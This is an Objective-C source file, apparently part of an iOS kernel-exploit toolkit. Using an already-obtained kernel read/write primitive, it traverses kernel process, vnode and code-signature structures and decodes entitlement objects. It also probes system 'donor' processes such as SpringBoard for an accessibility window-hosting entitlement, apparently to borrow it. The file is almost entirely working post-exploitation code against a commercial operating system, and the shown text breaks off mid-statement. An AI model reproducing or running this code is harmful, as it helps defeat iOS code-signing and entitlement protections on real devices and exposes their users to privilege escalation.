#import "hosted_overlay.h"

#import "demo_target.h"
#import "engine_log.h"
#import "engine_mem.h"
#import "engine_process.h"
#import "inject_engine.h"
#import "krw.h"
#import "krw_private.h"
#import "krw_runtime_diag.h"

#import <UIKit/UIKit.h>
#import <dlfcn.h>
#import <errno.h>
#import <mach/mach.h>
#import <objc/runtime.h>
#import <stdarg.h>
#import <stdlib.h>
#import <string.h>
#import <sys/mman.h>
#import <unistd.h>

extern int csops(pid_t pid, unsigned int ops, void *useraddr, size_t usersize);
enum {
    KREHOCSOpsStatus = 0,
    KREHOCSOpsEntitlementsBlob = 7,
    KREHOCSOpsDEREntitlementsBlob = 16,
};

// Offset of proc->p_textvp on iOS 27.2.1 (24B156); matches the 24B156
// lara_offsets table (off_proc_p_textvp = 1336 = 0x538). Fallback scanning
// is used if this candidate does not resolve to a vnode.
static const uint32_t KREHOProcTextVpOffset = 0x538;
static const uint32_t KREHOUbcInfoVnodeOffset = 0x10;
static const uint32_t KREHOUbcInfoCsBlobsOffset = 0x50;
static const size_t KREHOCSBlobReadSize = 0x180;
static const size_t KREHOReadOnlySize = 0xF0;
static const size_t KREHOEntitlementsObjectSize = 0x28;

static NSString *const KREHOWindowHostingEntitlement =
    @"com.apple.springboard.accessibility-window-hosting";

static uint64_t KREHOReadHexUInt64(NSString *text);

static void KREHostedEmit(KRELogBlock log, NSString *format, ...)
    NS_FORMAT_FUNCTION(2, 3);
static void KREHostedEmit(KRELogBlock log, NSString *format, ...) {
    va_list args;
    va_start(args, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    if (!line.length) return;
    KRELogFormat(@"[hosted] %@", line);
    if (log) log([@"[hosted] " stringByAppendingString:line]);
}

static NSString *KREHOHex(uint64_t value) {
    return [NSString stringWithFormat:@"0x%016llx", value];
}

// ---------------------------------------------------------------------------
// Pointer helpers (42-bit kernel VA, MTE/PAC top-byte tolerant)
// ---------------------------------------------------------------------------

typedef struct {
    uint64_t raw;
    uint64_t canonical;
    uint64_t access;
} KREHOPointer;

static BOOL KREHODecodePointer(uint64_t raw, KREHOPointer *out) {
    if (!raw) return NO;
    if ((raw >> 40) == 0xfffffdULL) {
        // 42-bit physical-aperture mapping pointer: keep verbatim.
        if (out) {
            out->raw = raw;
            out->canonical = raw;
            out->access = raw;
        }
        return YES;
    }
    const uint64_t mask = 0x3ffffffffffULL; // 42-bit kernel VA
    const uint64_t tagMask = 0x0f00000000000000ULL;
    uint64_t canonical = raw & mask;
    if (canonical & (UINT64_C(1) << 41)) canonical |= ~mask;
    uint64_t top = canonical >> 32;
    if (canonical == 0 || top < 0xfffffc00ULL || top > 0xfffffeffULL)
        return NO;
    if (out) {
        out->raw = raw;
        out->canonical = canonical;
        out->access = (canonical & ~tagMask) | (raw & tagMask);
    }
    return YES;
}

static BOOL KREHORead(uint64_t address, void *buffer, size_t size) {
    return krw_kreadbuf(address, buffer, size) == KRWStatusOK;
}

static BOOL KREHORead64Raw(uint64_t address, uint64_t *value) {
    return KREHORead(address, value, sizeof(*value));
}

static BOOL KREHOFollowRaw64(uint64_t address, KREHOPointer *out) {
    uint64_t raw = 0;
    if (!KREHORead64Raw(address, &raw)) return NO;
    return KREHODecodePointer(raw, out);
}

static NSString *KREHOReadCString(uint64_t address, size_t maxLength) {
    if (!address || maxLength == 0) return @"";
    NSMutableData *data = [NSMutableData dataWithLength:maxLength];
    if (!KREHORead(address, data.mutableBytes, maxLength)) return @"";
    const char *bytes = data.bytes;
    size_t length = strnlen(bytes, maxLength);
    if (length == 0) return @"";
    NSString *string = [[NSString alloc] initWithBytes:bytes
                                                length:length
                                              encoding:NSUTF8StringEncoding];
    return string ?: @"";
}

static NSData *KREHOReadData(uint64_t address, size_t length) {
    if (!address || length == 0 || length > (1u << 20)) return nil;
    NSMutableData *data = [NSMutableData dataWithLength:length];
    if (!KREHORead(address, data.mutableBytes, length)) return nil;
    return [data copy];
}

static uint32_t KREHOBe32(const void *bytes) {
    uint32_t value = 0;
    memcpy(&value, bytes, sizeof(value));
    return ntohl(value);
}

static uint64_t KREHOBe64(const void *bytes) {
    uint64_t value = 0;
    memcpy(&value, bytes, sizeof(value));
    return __builtin_bswap64(value);
}

static BOOL KREHODataContainsKey(NSData *data, NSString *key) {
    if (!data.length || !key.length) return NO;
    NSData *needle = [key dataUsingEncoding:NSUTF8StringEncoding];
    return [data rangeOfData:needle options:0 range:NSMakeRange(0, data.length)]
        .location != NSNotFound;
}

// ---------------------------------------------------------------------------
// csops helpers
// ---------------------------------------------------------------------------

static NSString *KREHOCSOPSEntitlementsXML(pid_t pid, int *outRC,
                                           int *outErrno) {
    size_t capacity = 1 << 16;
    uint8_t *buffer = calloc(1, capacity);
    if (!buffer) return nil;
    errno = 0;
    int rc = csops(pid, KREHOCSOpsEntitlementsBlob, buffer, capacity);
    int savedErrno = errno;
    if (outRC) *outRC = rc;
    if (outErrno) *outErrno = savedErrno;
    NSString *result = nil;
    if (rc != 0) {
        // A too-small buffer returns ERANGE and reports the required size in
        // the first 8 bytes; retry once with that size when it is sane.
        uint32_t needed = KREHOBe32(buffer + 4);
        if (savedErrno == ERANGE && needed > 8 && needed < (8u << 20)) {
            uint8_t *retry = realloc(buffer, needed);
            if (retry) {
                buffer = retry;
                errno = 0;
                rc = csops(pid, KREHOCSOpsEntitlementsBlob, buffer, needed);
                savedErrno = errno;
                if (outRC) *outRC = rc;
                if (outErrno) *outErrno = savedErrno;
                capacity = needed;
            }
        }
    }
    if (rc == 0) {
        uint32_t length = KREHOBe32(buffer + 4);
        if (length > 8 && length <= capacity) {
            result = [[NSString alloc] initWithBytes:buffer + 8
                                              length:length - 8
                                            encoding:NSUTF8StringEncoding] ?:
                @"";
        }
    }
    free(buffer);
    return result;
}

static uint32_t KREHOCSOPSStatusFlags(pid_t pid) {
    uint32_t flags = 0;
    if (csops(pid, KREHOCSOpsStatus, &flags, sizeof(flags)) != 0) return 0;
    return flags;
}

// ---------------------------------------------------------------------------
// Kernel structure resolution: proc -> p_textvp -> vnode -> ubc_info -> cs_blob
// ---------------------------------------------------------------------------

typedef struct {
    KREHOPointer proc;
    KREHOPointer textVp;
    KREHOPointer vnode;
    uint32_t vnodeUbcInfoOffset;
    KREHOPointer ubcInfo;
    uint32_t ubcInfoCsBlobsOffset;
    KREHOPointer csBlob;
} KREHOChain;

static BOOL KREHOResolveVnodeToCSBlob(KREHOPointer vnode, KREHOChain *chain) {
    uint8_t vnodeBytes[0x220];
    if (!KREHORead(vnode.access, vnodeBytes, sizeof(vnodeBytes))) return NO;
    for (uint32_t off = 0x8; off + 8 <= sizeof(vnodeBytes); off += 8) {
        uint64_t raw = 0;
        memcpy(&raw, vnodeBytes + off, sizeof(raw));
        KREHOPointer ubc;
        if (!KREHODecodePointer(raw, &ubc)) continue;
        uint8_t ubcBytes[0x60];
        if (!KREHORead(ubc.access, ubcBytes, sizeof(ubcBytes))) continue;
        KREHOPointer uiVnode;
        if (!KREHODecodePointer(*(uint64_t *)(ubcBytes + KREHOUbcInfoVnodeOffset),
                                &uiVnode) ||
            uiVnode.canonical != vnode.canonical) continue;
        KREHOPointer csBlob;
        if (!KREHODecodePointer(*(uint64_t *)(ubcBytes + KREHOUbcInfoCsBlobsOffset),
                                &csBlob)) continue;
        uint8_t blobHead[0x20];
        if (!KREHORead(csBlob.access, blobHead, sizeof(blobHead))) continue;
        KREHOPointer csbVnode;
        if (!KREHODecodePointer(*(uint64_t *)(blobHead + 8), &csbVnode) ||
            csbVnode.canonical != vnode.canonical) continue;
        chain->vnode = vnode;
        chain->vnodeUbcInfoOffset = off;
        chain->ubcInfo = ubc;
        chain->ubcInfoCsBlobsOffset = KREHOUbcInfoCsBlobsOffset;
        chain->csBlob = csBlob;
        return YES;
    }
    return NO;
}

static BOOL KREHOResolveProcChain(KREHOPointer proc, KREHOChain *chain,
                                  NSString **error) {
    memset(chain, 0, sizeof(*chain));
    chain->proc = proc;
    KREHOPointer textVp;
    if (KREHOFollowRaw64(proc.access + KREHOProcTextVpOffset, &textVp) &&
        KREHOResolveVnodeToCSBlob(textVp, chain)) {
        chain->textVp = textVp;
        return YES;
    }
    // Fallback: scan proc fields around the expected p_textvp offset.
    uint8_t procBytes[0x120];
    const uint32_t scanStart = KREHOProcTextVpOffset - 0x40;
    if (KREHORead(proc.access + scanStart, procBytes, sizeof(procBytes))) {
        for (uint32_t off = 0; off + 8 <= sizeof(procBytes); off += 8) {
            KREHOPointer candidate;
            if (!KREHODecodePointer(*(uint64_t *)(procBytes + off),
                                    &candidate)) continue;
            if (KREHOResolveVnodeToCSBlob(candidate, chain)) {
                chain->textVp = candidate;
                if (error) *error = [NSString stringWithFormat:
                    @"p_textvp resolved via fallback offset 0x%x (expected 0x%x)",
                    scanStart + off, KREHOProcTextVpOffset];
                return YES;
            }
        }
    }
    if (error) *error = @"proc->p_textvp -> vnode -> ubc_info -> cs_blob did not resolve";
    return NO;
}

// ---------------------------------------------------------------------------
// cs_blob + OSEntitlements (H / R) inspection
// ---------------------------------------------------------------------------

typedef struct {
    BOOL valid;
    KREHOPointer H;
    KREHOPointer R;
    uint32_t hReadOnlyFieldOffset;
    uint64_t hReadOnlyRaw;
    uint64_t ownerRaw;
} KREHOSelfEntitlements;

static BOOL KREHOCheckEntitlementsCandidate(KREHOPointer candidate,
                                            KREHOSelfEntitlements *out) {
    uint8_t hBytes[KREHOEntitlementsObjectSize];
    if (!KREHORead(candidate.access, hBytes, sizeof(hBytes))) return NO;
    uint64_t rawR = *(uint64_t *)(hBytes + 0x10);
    KREHOPointer R;
    if (!KREHODecodePointer(rawR, &R)) return NO;
    uint8_t rOwner[8];
    if (!KREHORead(R.access, rOwner, sizeof(rOwner))) return NO;
    uint64_t ownerRaw = *(uint64_t *)rOwner;
    KREHOPointer owner;
    if (!KREHODecodePointer(ownerRaw, &owner) ||
        owner.canonical != candidate.canonical) return NO;
    if (out) {
        memset(out, 0, sizeof(*out));
        out->valid = YES;
        out->H = candidate;
        out->R = R;
        out->hReadOnlyFieldOffset = 0x10;
        out->hReadOnlyRaw = rawR;
        out->ownerRaw = ownerRaw;
    }
    return YES;
}

typedef struct {
    BOOL valid;
    KREHOPointer vnode;
    KREHOPointer csBlob;
    KREHOPointer memKaddr;
    uint32_t memKaddrFieldOffset;
    uint32_t superblobLength;
    uint64_t xmlBlobPtr;
    uint32_t xmlBlobFieldOffset;
    uint64_t derBlobPtr;
    uint32_t derBlobFieldOffset;
    uint64_t cdBlobPtr;
    uint32_t cdBlobFieldOffset;
    uint32_t csbEntitlementsFieldOffset;
    KREHOSelfEntitlements entitlements;
} KREHOCSBlobInfo;

static BOOL KREHOInspectCSBlob(KREHOChain *chain, KREHOCSBlobInfo *info,
                               NSData **outSuperblob, NSData **outXML,
                               NSData **outDER, NSString **error) {
    memset(info, 0, sizeof(*info));
    info->csBlob = chain->csBlob;
    info->vnode = chain->vnode;
    if (outSuperblob) *outSuperblob = nil;
    if (outXML) *outXML = nil;
    if (outDER) *outDER = nil;

    uint8_t blobBytes[KREHOCSBlobReadSize];
    if (!KREHORead(chain->csBlob.access, blobBytes, sizeof(blobBytes))) {
        if (error) *error = @"cs_blob read failed";
        return NO;
    }

    // 1. Find the code-signature superblob pointer (csb_mem_kaddr).
    for (uint32_t off = 0x18; off + 8 <= sizeof(blobBytes); off += 8) {
        uint64_t raw = 0;
        memcpy(&raw, blobBytes + off, sizeof(raw));
        KREHOPointer candidate;
        if (!KREHODecodePointer(raw, &candidate)) continue;
        uint8_t head[8];
        if (!KREHORead(candidate.access, head, sizeof(head))) continue;
        uint32_t magic = KREHOBe32(head);
        uint32_t length = KREHOBe32(head + 4);
        if (magic == 0xfade0cc0 && length >= 12 && length <= (1u << 20)) {
            info->memKaddr = candidate;
            info->memKaddrFieldOffset = off;
            info->superblobLength = length;
            break;
        }
    }
    if (info->superblobLength == 0) {
        if (error) *error = @"cs_blob superblob pointer not found";
        return NO;
    }
    uint64_t memLo = info->memKaddr.canonical;
    uint64_t memHi = memLo + info->superblobLength;

    // 2. Find embedded blob pointers + OSEntitlements object candidate.
    for (uint32_t off = 0x18; off + 8 <= sizeof(blobBytes); off += 8) {
        uint64_t raw = 0;
        memcpy(&raw, blobBytes + off, sizeof(raw));
        if (!raw) continue;
        KREHOPointer candidate;
        if (!KREHODecodePointer(raw, &candidate)) continue;
        if (candidate.canonical >= memLo && candidate.canonical < memHi) {
            uint8_t head[8];
            if (!KREHORead(candidate.access, head, sizeof(head))) continue;
            uint32_t magic = KREHOBe32(head);
            if (magic == 0xfade7171) {
                info->xmlBlobPtr = raw;
                info->xmlBlobFieldOffset = off;
            } else if (magic == 0xfade7172) {
                info->derBlobPtr = raw;
                info->derBlobFieldOffset = off;
            } else if (magic == 0xfade0c02) {
                info->cdBlobPtr = raw;
                info->cdBlobFieldOffset = off;
            }
            continue;
        }
        if (off < 0x80) continue;
        if (candidate.canonical == chain->csBlob.canonical ||
            candidate.canonical == chain->vnode.canonical) continue;
        KREHOSelfEntitlements ents;
        if (KREHOCheckEntitlementsCandidate(candidate, &ents)) {
            info->entitlements = ents;
            info->csbEntitlementsFieldOffset = off;
        }
    }

    // 3. Read and parse the superblob.
    NSData *superblob = KREHOReadData(info->memKaddr.access,
                                      info->superblobLength);
    if (!superblob) {
        if (error) *error = @"superblob read failed";
        return NO;
    }
    if (outSuperblob) *outSuperblob = superblob;
    const uint8_t *sb = superblob.bytes;
    uint32_t count = KREHOBe32(sb + 8);
    for (uint32_t i = 0; i < count; ++i) {
        uint32_t indexOffset = 12 + i * 8;
        if (indexOffset + 8 > superblob.length) break;
        uint32_t type = KREHOBe32(sb + indexOffset);
        uint32_t offset = KREHOBe32(sb + indexOffset + 4);
        if (offset + 8 > superblob.length) continue;
        uint32_t blobMagic = KREHOBe32(sb + offset);
        uint32_t blobLength = KREHOBe32(sb + offset + 4);
        if (blobLength < 8 || offset + blobLength > superblob.length)
            continue;
        NSData *blob = [superblob subdataWithRange:
            NSMakeRange(offset, blobLength)];
        if (type == 5 || blobMagic == 0xfade7171) {
            NSData *xml = [superblob subdataWithRange:
                NSMakeRange(offset + 8, blobLength - 8)];
            if (outXML) *outXML = xml;
        } else if (type == 7 || blobMagic == 0xfade7172) {
            NSData *der = [superblob subdataWithRange:
                NSMakeRange(offset + 8, blobLength - 8)];
            if (outDER) *outDER = der;
        }
        (void)blob;
    }
    info->valid = YES;
    return YES;
}

// Reads the OSEntitlementsReadOnly object and extracts DER / XML entitlement
// blobs for donor verification and inspection.
static NSDictionary<NSString *, id> *KREHOInspectReadOnly(
    KREHOPointer R, KRELogBlock log, BOOL logDetails) {
    NSMutableDictionary *result = [NSMutableDictionary dictionary];
    uint8_t rBytes[KREHOReadOnlySize];
    if (!KREHORead(R.access, rBytes, sizeof(rBytes))) {
        result[@"error"] = @"OSEintitlementsReadOnly read failed";
        return result;
    }
    uint64_t ownerRaw = *(uint64_t *)(rBytes + 0x00);
    uint64_t derStartA = *(uint64_t *)(rBytes + 0x30);
    uint64_t derEndA = *(uint64_t *)(rBytes + 0x38);
    uint64_t legDerStartA = *(uint64_t *)(rBytes + 0xB0);
    uint64_t legDerEndA = *(uint64_t *)(rBytes + 0xB8);
    uint64_t ceCtxPtrA = *(uint64_t *)(rBytes + 0xD0);
    uint64_t identityA = *(uint64_t *)(rBytes + 0xD8);
    uint64_t blobA = *(uint64_t *)(rBytes + 0xE0);
    uint8_t bool0 = rBytes[0xE8];
    uint8_t bool1 = rBytes[0xE9];
    uint8_t managed = rBytes[0x40];

    result[@"owner_raw"] = KREHOHex(ownerRaw);
    result[@"der_start_raw"] = KREHOHex(derStartA);
    result[@"der_end_raw"] = KREHOHex(derEndA);
    result[@"legacy_der_start_raw"] = KREHOHex(legDerStartA);
    result[@"legacy_der_end_raw"] = KREHOHex(legDerEndA);
    result[@"ce_context_ptr_raw"] = KREHOHex(ceCtxPtrA);
    result[@"identity_raw"] = KREHOHex(identityA);
    result[@"blob_e0_raw"] = KREHOHex(blobA);
    result[@"bool_e8"] = @(bool0);
    result[@"bool_e9"] = @(bool1);
    result[@"managed"] = @(managed);

    NSMutableArray<NSData *> *entitlementBlobs = [NSMutableArray array];

    KREHOPointer derStart, derEnd;
    if (KREHODecodePointer(derStartA, &derStart) &&
        KREHODecodePointer(derEndA, &derEnd) &&
        derEnd.canonical > derStart.canonical &&
        derEnd.canonical - derStart.canonical <= 0x10000) {
        size_t length = (size_t)(derEnd.canonical - derStart.canonical);
        NSData *der = KREHOReadData(derStart.access, length);
        result[@"der_length"] = @(length);
        if (der) {
            [entitlementBlobs addObject:der];
            result[@"der_has_hosting_key"] =
                @(KREHODataContainsKey(der, KREHOWindowHostingEntitlement));
            if (logDetails) {
                KREHostedEmit(log,
                    @"R CEQueryContext DER: 0x%llx..0x%llx (%zu bytes) hostingKey=%d prefix=%@",
                    derStart.canonical, derEnd.canonical, length,
                    KREHODataContainsKey(der, KREHOWindowHostingEntitlement),
                    [[der subdataWithRange:NSMakeRange(0,
                        MIN((NSUInteger)24, der.length))] description]);
            }
        }
    } else {
        result[@"der_length"] = @0;
    }

    KREHOPointer legStart, legEnd;
    if (KREHODecodePointer(legDerStartA, &legStart) &&
        KREHODecodePointer(legDerEndA, &legEnd) &&
        legEnd.canonical > legStart.canonical &&
        legEnd.canonical - legStart.canonical <= 0x10000 &&
        legStart.canonical != derStart.canonical) {
        size_t length = (size_t)(legEnd.canonical - legStart.canonical);
        NSData *der = KREHOReadData(legStart.access, length);
        result[@"legacy_der_length"] = @(length);
        if (der) {
            [entitlementBlobs addObject:der];
            result[@"legacy_der_has_hosting_key"] =
                @(KREHODataContainsKey(der, KREHOWindowHostingEntitlement));
            if (logDetails) {
                KREHostedEmit(log,
                    @"R legacy _CEContext DER: 0x%llx..0x%llx (%zu bytes) hostingKey=%d",
                    legStart.canonical, legEnd.canonical, length,
                    KREHODataContainsKey(der, KREHOWindowHostingEntitlement));
            }
        }
    }

    KREHOPointer blobPtr;
    if (KREHODecodePointer(blobA, &blobPtr)) {
        uint8_t head[8];
        if (KREHORead(blobPtr.access, head, sizeof(head))) {
            uint32_t magic = KREHOBe32(head);
            uint32_t length = KREHOBe32(head + 4);
            result[@"blob_e0_magic"] = KREHOHex(magic);
            result[@"blob_e0_length"] = @(length);
            if ((magic == 0xfade7171 || magic == 0xfade7172) &&
                length >= 8 && length <= 0x10000) {
                NSData *blob = KREHOReadData(blobPtr.access, length);
                if (blob) {
                    NSData *payload = [blob subdataWithRange:
                        NSMakeRange(8, blob.length - 8)];
                    [entitlementBlobs addObject:payload];
                    result[@"blob_e0_has_hosting_key"] =
                        @(KREHODataContainsKey(payload,
                                               KREHOWindowHostingEntitlement));
                    if (magic == 0xfade7171) {
                        NSString *xml = [[NSString alloc] initWithData:payload
                            encoding:NSUTF8StringEncoding];
                        if (xml) result[@"blob_e0_xml"] = xml;
                    }
                    if (logDetails) {
                        NSString *xmlPreview = @"";
                        if (magic == 0xfade7171) {
                            NSString *xmlString = [[NSString alloc]
                                initWithData:payload
                                    encoding:NSUTF8StringEncoding];
                            if (xmlString.length) {
                                xmlPreview = [@" xml=" stringByAppendingString:
                                    [xmlString substringToIndex:
                                        MIN((NSUInteger)160, xmlString.length)]];
                            }
                        }
                        KREHostedEmit(log,
                            @"R+0xE0 blob: ptr=0x%llx magic=0x%08x len=%u hostingKey=%d%@",
                            blobPtr.canonical, magic, length,
                            KREHODataContainsKey(payload,
                                KREHOWindowHostingEntitlement),
                            xmlPreview);
                    }
                }
            }
        }
    }

    KREHOPointer identity;
    if (KREHODecodePointer(identityA, &identity)) {
        NSString *identityString = KREHOReadCString(identity.access, 128);
        if (identityString.length) result[@"identity"] = identityString;
        if (logDetails && identityString.length) {
            KREHostedEmit(log, @"R identity: %@", identityString);
        }
    }

    BOOL hasKey = NO;
    for (NSData *blob in entitlementBlobs) {
        if (KREHODataContainsKey(blob, KREHOWindowHostingEntitlement)) {
            hasKey = YES;
            break;
        }
    }
    result[@"has_hosting_key"] = @(hasKey);
    return result;
}

// ---------------------------------------------------------------------------
// Process-level probe
// ---------------------------------------------------------------------------

static NSDictionary<NSString *, id> *KREHOProbePID(
    NSString *processName, pid_t pid, uint64_t procCanonicalHint,
    uint64_t procAccessHint, KRELogBlock log, BOOL logDetails,
    KREHOCSBlobInfo *outBlobInfo, KREHOChain *outChain) {
    NSMutableDictionary *result = [NSMutableDictionary dictionary];
    result[@"name"] = processName ?: @"?";
    result[@"pid"] = @(pid);

    KREHOPointer proc;
    if (procCanonicalHint && procAccessHint) {
        proc.raw = procAccessHint;
        proc.canonical = procCanonicalHint;
        proc.access = procAccessHint;
    } else {
        uint64_t procAddress = 0;
        NSString *resolveError = nil;
        if (!RCDemoResolveProcByPID(pid, &procAddress, &resolveError) ||
            !KREHODecodePointer(procAddress, &proc)) {
            result[@"error"] = [NSString stringWithFormat:
                @"proc resolution failed: %@", resolveError ?: @"unknown"];
            return result;
        }
    }
    result[@"proc"] = KREHOHex(proc.canonical);

    KREHOChain chain;
    NSString *chainError = nil;
    if (!KREHOResolveProcChain(proc, &chain, &chainError)) {
        result[@"error"] = chainError ?: @"chain resolution failed";
        return result;
    }
    result[@"p_textvp"] = KREHOHex(chain.textVp.canonical);
    result[@"vnode"] = KREHOHex(chain.vnode.canonical);
    result[@"vnode_ubcinfo_offset"] = @(chain.vnodeUbcInfoOffset);
    result[@"ubc_info"] = KREHOHex(chain.ubcInfo.canonical);
    result[@"ubc_info_cs_blobs_offset"] = @(chain.ubcInfoCsBlobsOffset);
    result[@"cs_blob"] = KREHOHex(chain.csBlob.canonical);
    if (logDetails) {
        KREHostedEmit(log,
            @"[%@ pid=%d] proc=%@ p_textvp=%@ vnode=%@ (ubc_info@+0x%x) ubc_info=%@ (cs_blobs@+0x%x) cs_blob=%@",
            processName ?: @"?", pid, KREHOHex(proc.canonical),
            KREHOHex(chain.textVp.canonical), KREHOHex(chain.vnode.canonical),
            chain.vnodeUbcInfoOffset, KREHOHex(chain.ubcInfo.canonical),
            chain.ubcInfoCsBlobsOffset, KREHOHex(chain.csBlob.canonical));
    }

    KREHOCSBlobInfo info;
    NSData *superblob = nil, *xml = nil, *der = nil;
    NSString *inspectError = nil;
    if (!KREHOInspectCSBlob(&chain, &info, &superblob, &xml, &der,
                            &inspectError)) {
        result[@"error"] = inspectError ?: @"cs_blob inspection failed";
        return result;
    }
    if (outBlobInfo) *outBlobInfo = info;
    if (outChain) *outChain = chain;

    result[@"cs_blob_mem_kaddr_field_offset"] = @(info.memKaddrFieldOffset);
    result[@"cs_blob_mem_kaddr"] = KREHOHex(info.memKaddr.canonical);
    result[@"cs_blob_superblob_length"] = @(info.superblobLength);
    result[@"cs_blob_xml_field_offset"] = @(info.xmlBlobFieldOffset);
    result[@"cs_blob_der_field_offset"] = @(info.derBlobFieldOffset);
    result[@"cs_blob_cd_field_offset"] = @(info.cdBlobFieldOffset);
    if (xml.length) {
        NSString *xmlString = [[NSString alloc] initWithData:xml
                                                     encoding:NSUTF8StringEncoding];
        result[@"cs_blob_xml_length"] = @(xml.length);
        if (xmlString) result[@"cs_blob_xml"] = xmlString;
    }
    if (der.length) {
        result[@"cs_blob_der_length"] = @(der.length);
        result[@"cs_blob_der_has_hosting_key"] =
            @(KREHODataContainsKey(der, KREHOWindowHostingEntitlement));
    }
    result[@"cs_blob_entitlements_field_offset"] =
        @(info.csbEntitlementsFieldOffset);
    result[@"has_osentitlements"] = @(info.entitlements.valid);
    if (logDetails) {
        KREHostedEmit(log,
            @"[%@] cs_blob offsets: mem_kaddr@+0x%x=%@ len=%u xml@+0x%x der@+0x%x cd@+0x%x entitlements@+0x%x",
            processName ?: @"?", info.memKaddrFieldOffset,
            KREHOHex(info.memKaddr.canonical), info.superblobLength,
            info.xmlBlobFieldOffset, info.derBlobFieldOffset,
            info.cdBlobFieldOffset, info.csbEntitlementsFieldOffset);
        if (xml.length) {
            NSString *xmlString = [[NSString alloc] initWithData:xml
                                                         encoding:NSUTF8StringEncoding];
            KREHostedEmit(log, @"[%@] signature XML entitlements: %@",
                          processName ?: @"?", xmlString ?: @"(non-utf8)");
        } else {
            KREHostedEmit(log, @"[%@] signature has no XML entitlements blob",
                          processName ?: @"?");
        }
        if (der.length) {
            KREHostedEmit(log,
                @"[%@] signature DER entitlements: %lu bytes hostingKey=%d",
                processName ?: @"?", (unsigned long)der.length,
                KREHODataContainsKey(der, KREHOWindowHostingEntitlement));
        }
    }

    if (!info.entitlements.valid) {
        result[@"error"] = @"OSEntitlements object not found in cs_blob";
        if (logDetails) {
            KREHostedEmit(log,
                @"[%@] OSEntitlements object not found (cs_blob may have no entitlements or layout differs)",
                processName ?: @"?");
        }
        return result;
    }
    result[@"H"] = KREHOHex(info.entitlements.H.canonical);
    result[@"R"] = KREHOHex(info.entitlements.R.canonical);
    result[@"H_readonly_raw"] = KREHOHex(info.entitlements.hReadOnlyRaw);
    result[@"H_owner_raw"] = KREHOHex(info.entitlements.ownerRaw);
    if (logDetails) {
        KREHostedEmit(log,
            @"[%@] OSEntitlements H=%@ R=%@ (H+0x%x raw=%@ R->owner=%@)",
            processName ?: @"?", KREHOHex(info.entitlements.H.canonical),
            KREHOHex(info.entitlements.R.canonical),
            info.entitlements.hReadOnlyFieldOffset,
            KREHOHex(info.entitlements.hReadOnlyRaw),
            KREHOHex(info.entitlements.ownerRaw));
    }
    NSDictionary *rInfo = KREHOInspectReadOnly(info.entitlements.R, log,
                                               logDetails);
    result[@"readonly"] = rInfo;
    result[@"has_hosting_key"] = rInfo[@"has_hosting_key"] ?: @NO;
    return result;
}

static NSDictionary<NSString *, id> *KREHOProbeSelf(KRELogBlock log,
                                                    BOOL logDetails,
                                                    KREHOCSBlobInfo *outInfo,
                                                    KREHOChain *outChain,
                                                    NSString **error) {
    if (!krw_is_ready()) {
        if (error) *error = @"KRW is not initialized";
        return nil;
    }
    if (RCDemoCurrentTarget() != RCDemoTargetDuo ||
        RCDemoCurrentLayout() == NULL) {
        if (error) *error = @"Duo layout is not resolved";
        return nil;
    }
    NSDictionary *selfInfo = KREHOProbePID(@"self", getpid(), 0, 0, log,
                                           logDetails, outInfo, outChain);
    if (![selfInfo[@"has_osentitlements"] boolValue]) {
        if (error) *error = selfInfo[@"error"] ?: @"self OSEntitlements not found";
    }
    return selfInfo;
}

// ---------------------------------------------------------------------------
// Public probe
// ---------------------------------------------------------------------------

NSDictionary<NSString *, id> *KREEntitlementProbe(KRELogBlock log,
                                                  NSString **error) {
    if (error) *error = nil;
    if (!krw_is_ready()) {
        NSString *message = @"KRW is not initialized; run the exploit first";
        if (error) *error = message;
        KREHostedEmit(log, @"probe refused: %@", message);
        return nil;
    }
    KREHostedEmit(log, @"=== Entitlement probe begin (pid=%d) ===", getpid());
    NSMutableDictionary *result = [NSMutableDictionary dictionary];

    uint32_t csFlags = KREHOCSOPSStatusFlags(getpid());
    int csopsRC = 0, csopsErrno = 0;
    NSString *selfXML = KREHOCSOPSEntitlementsXML(getpid(), &csopsRC, &csopsErrno);
    KREHostedEmit(log,
        @"csops self: cs_flags=0x%08x entitlements_rc=%d errno=%d xml_len=%lu",
        csFlags, csopsRC, csopsErrno, (unsigned long)selfXML.length);
    if (selfXML.length) {
        KREHostedEmit(log, @"csops self XML: %@",
                      [selfXML substringToIndex:MIN((NSUInteger)600,
                                                    selfXML.length)]);
    }
    result[@"cs_flags"] = @(csFlags);
    result[@"csops_entitlements_rc"] = @(csopsRC);
    result[@"csops_entitlements_errno"] = @(csopsErrno);
    result[@"csops_xml"] = selfXML ?: @"";

    NSString *probeError = nil;
    KREHOCSBlobInfo selfBlob;
    KREHOChain selfChain;
    memset(&selfBlob, 0, sizeof(selfBlob));
    memset(&selfChain, 0, sizeof(selfChain));
    NSDictionary *selfProbe = KREHOProbeSelf(log, YES, &selfBlob, &selfChain,
                                             &probeError);
    result[@"self_probe"] = selfProbe ?: @{};
    if (!selfProbe) {
        NSString *message = probeError ?: @"self probe failed";
        if (error) *error = message;
        KREHostedEmit(log, @"probe failed: %@", message);
        return result;
    }

    // Probe common donor processes for the window-hosting entitlement.
    NSMutableArray<NSDictionary *> *donorProbes = [NSMutableArray array];
    NSString *listError = nil;
    NSArray<NSDictionary<NSString *, id> *> *processes =
        KRESnapshotProcesses(&listError);
    if (!processes) {
        KREHostedEmit(log, @"process list failed: %@", listError ?: @"unknown");
    } else {
        NSDictionary<NSString *, NSNumber *> *pidByName = @{};
        NSMutableDictionary *pids = [NSMutableDictionary dictionary];
        for (NSDictionary *process in processes) {
            NSString *name = process[@"name"];
            NSNumber *pid = process[@"pid"];
            if (name.length && pid) pids[name] = pid;
        }
        pidByName = pids;
        NSArray<NSString *> *names = @[
            @"assistivetouchd", @"AccessibilityUIServer", @"axassetsd",
            @"SpringBoard", @"backboardd", @"Preferences",
        ];
        for (NSString *name in names) {
            NSNumber *pidNumber = pidByName[name];
            if (!pidNumber) {
                [donorProbes addObject:@{@"name": name,
                    @"running": @NO}];
                continue;
            }
            NSDictionary *probe = KREHOProbePID(name, pidNumber.intValue,
                                                0, 0, log, NO, NULL, NULL);
            int rc = 0, err = 0;
            NSString *xml = KREHOCSOPSEntitlementsXML(pidNumber.intValue, &rc, &err);
            NSMutableDictionary *entry = [probe mutableCopy] ?: [NSMutableDictionary dictionary];
            entry[@"running"] = @YES;
            entry[@"csops_rc"] = @(rc);
            entry[@"csops_errno"] = @(err);
            entry[@"csops_has_hosting_key"] =
                @([xml containsString:KREHOWindowHostingEntitlement]);
            [donorProbes addObject:entry];
            KREHostedEmit(log,
                @"donor probe %@ pid=%d: hasH=%d hasKey=%d csops_rc=%d errno=%d H=%@ R=%@",
